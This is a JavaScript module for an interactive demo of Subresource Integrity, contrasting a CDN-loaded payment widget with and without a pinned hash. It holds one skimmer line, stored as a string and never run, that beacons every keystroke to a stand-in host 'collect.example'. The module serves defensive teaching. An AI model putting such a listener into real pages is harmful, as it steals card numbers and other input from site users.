import { wireToggleDemo } from './_demo-utils.js';

const OK = 'color-mix(in srgb, #2F8A4A 70%, var(--casebook-ink))';
const BAD = 'color-mix(in srgb, #CC4B3C 70%, var(--casebook-ink))';
const BTN = 'min-height:40px;padding:6px 12px;border-radius:6px;font:inherit;font-size:13px;cursor:pointer;background:var(--casebook-bg);color:var(--casebook-ink);border:1px solid var(--casebook-border);';
const URL_ = 'https://cdn.pay.example/widget@3.2.1.js';
const ORIGINAL = '/* pay-widget 3.2.1 */\nwindow.PayWidget = { mount(el) { el.dataset.ready = "1"; } };\n';
const SKIMMER = 'document.addEventListener("input", (e) => navigator.sendBeacon("https://collect.example", e.target.value));\n';

const b64 = (buf) => btoa(String.fromCharCode(...new Uint8Array(buf)));
const sri = async (text) => 'sha384-' + b64(await crypto.subtle.digest('SHA-384', new TextEncoder().encode(text)));

async function setup(vp, mode) {
  const pinned = await sri(ORIGINAL);
  vp.innerHTML = `
    <label style="display:flex;gap:8px;align-items:center;font-size:13px;color:var(--casebook-ink);min-height:40px;">
      <input type="checkbox" data-hacked style="width:20px;height:20px;"> The CDN has been compromised
    </label>
    <pre style="margin:6px 0 0;padding:8px 10px;border:1px solid var(--casebook-border);border-radius:8px;font-size:12px;overflow:auto;"><code>&lt;script src="${URL_}"${mode === 'fixed' ? `\n  integrity="${pinned.slice(0, 22)}…"\n  crossorigin="anonymous"` : ''}&gt;&lt;/script&gt;</code></pre>
    <button type="button" data-load style="${BTN}font-weight:600;margin-top:8px;">Load checkout</button>
    <div data-checkout style="margin-top:10px;"></div>
    <div data-out role="status" style="margin-top:8px;font-size:13px;line-height:1.6;color:var(--casebook-ink);word-break:break-word;"></div>`;

  const $ = (s) => vp.querySelector(s);
  $('[data-load]').addEventListener('click', async () => {
    const served = $('[data-hacked]').checked ? ORIGINAL + SKIMMER : ORIGINAL;
    const got = await sri(served);
    const blocked = mode === 'fixed' && got !== pinned;
    const skimming = !blocked && served !== ORIGINAL;
    $('[data-checkout]').innerHTML = blocked
      ? `<p style="margin:0;padding:10px;border:1px dashed var(--casebook-border);border-radius:8px;font-size:13px;color:var(--casebook-ink);">Card payments are unavailable right now. You can still pay by bank transfer.</p>`
      : `<label style="display:block;font-size:13px;color:var(--casebook-ink);">Card number<input data-card inputmode="numeric" autocomplete="off" style="display:block;width:100%;box-sizing:border-box;margin-top:4px;min-height:40px;padding:6px 8px;border:1px solid var(--casebook-border);border-radius:6px;font:inherit;background:var(--casebook-bg);color:var(--casebook-ink);"></label>`;
    let sent = 0;
    const report = () => {
      $('[data-out]').innerHTML = blocked
        ? `Served file hashes to <code>${got.slice(0, 22)}…</code>, not the pinned <code>${pinned.slice(0, 22)}…</code>. <strong style="color:${OK};">The browser refuses to run it</strong>, and the page falls back.`
        : skimming
          ? `The script ran. <strong style="color:${BAD};">Keystrokes sent to collect.example: ${sent}</strong>. Type in the card field. (Nothing leaves this page.)`
          : `Served file matches <code>${got.slice(0, 22)}…</code>. <strong style="color:${OK};">Widget ran normally.</strong>`;
    };
    $('[data-card]')?.addEventListener('input', () => { if (skimming) { sent += 1; report(); } });
    report();
  });
}

export function initDemo(root) {
  wireToggleDemo(root, {
    renderBroken: (vp) => { setup(vp, 'broken'); },
    renderFixed: (vp) => { setup(vp, 'fixed'); },
  });
}
